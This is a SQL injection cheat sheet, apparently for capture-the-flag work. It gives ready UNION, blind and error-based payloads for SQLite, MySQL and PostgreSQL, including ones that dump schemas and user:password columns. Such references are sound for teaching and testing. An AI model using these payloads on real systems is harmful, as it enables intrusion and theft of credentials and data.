# SQL Injection — engine fingerprints & extraction recipes

## 1. Confirm injectable (differential probe)
```
x'        → error / different page   (odd quote breaks the string)
x''       → back to normal           (even quote heals it)  ⇒ string context SQLi
1 AND 1=1 → normal   |  1 AND 1=2 → different   ⇒ numeric context / boolean-blind
```
A raw DB error in the response is the best gift — it names the engine and often the query shape.

## 2. Fingerprint by error string
| Error fragment | Engine |
|---|---|
| `near "X": syntax error` | **SQLite** |
| `You have an error in your SQL syntax; ... MariaDB/MySQL` | MySQL/MariaDB |
| `unterminated quoted string at or near` / `pg_query` | PostgreSQL |
| `ORA-00933` / `ORA-01756` | Oracle |
| `Unclosed quotation mark after the character string` | MSSQL |

Version fns: SQLite `sqlite_version()` · MySQL/PG `version()` · MSSQL `@@version`.

## 3. Read the query shape from the error
The error echoes the leftover after your quote. `... near "s": syntax error` from input `World's` ⇒ query is `... LIKE '%<input>%'`. A `near "UNION"` / `near ")"` when you inject `UNION` ⇒ your input sits **inside parentheses** (multi-column `(a LIKE .. OR b LIKE ..)`), so close the paren first: `')  UNION ...`.

## 4. Column count
```
' ORDER BY 1-- -   ... increase until error   ⇒ N-1 columns
' UNION SELECT 1,2,3-- -   ... adjust until it renders
```
Watch which UNION column is echoed to the page (the "reflected" column) — put your data there.

## 5. UNION extraction
Make the base query return nothing (`zzz'`) so only your UNION rows render.

**SQLite — schema then data:**
```sql
zzz') UNION SELECT sql,2,3 FROM sqlite_master-- -                       -- all CREATE TABLEs
zzz') UNION SELECT group_concat(name),2,3 FROM sqlite_master WHERE type='table'-- -
zzz') UNION SELECT group_concat(title,':'),2,group_concat(description,':') FROM books WHERE is_secret=1-- -
```
Newlines in `sql` truncate HTML greps — wrap `replace(sql,char(10),' ')`.

**MySQL:**
```sql
' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT group_concat(user,0x3a,pass),2,3 FROM users-- -
```
`--` comment needs a trailing space/char in MySQL: use `-- -` or `#`.

**PostgreSQL:** `string_agg(col,',')`, casts `::text`, `information_schema` same as MySQL.

## 6. When there's no visible output
- **Boolean-blind:** `AND substr((SELECT flag FROM ..),1,1)='b'` → page differs on true. Binary-search each char.
- **Error-blind:** force an error on true — SQLite `AND CASE WHEN (cond) THEN 1 ELSE load_extension(1) END`; MySQL `AND extractvalue(1,concat(0x7e,(subquery)))` leaks in the error text.
- **Time-blind:** MySQL `AND sleep(3)`, PG `AND pg_sleep(3)`, SQLite `AND 1=(SELECT ... )` heavy query. Measure response time.
- `scripts/inject.py` can drive boolean/time extraction char-by-char.

## 7. Stacked queries
Only some drivers allow `; DROP ...`. Python `sqlite3.execute` does NOT (one statement); `executescript` does. Rarely needed for CTF reads — UNION/blind is enough.
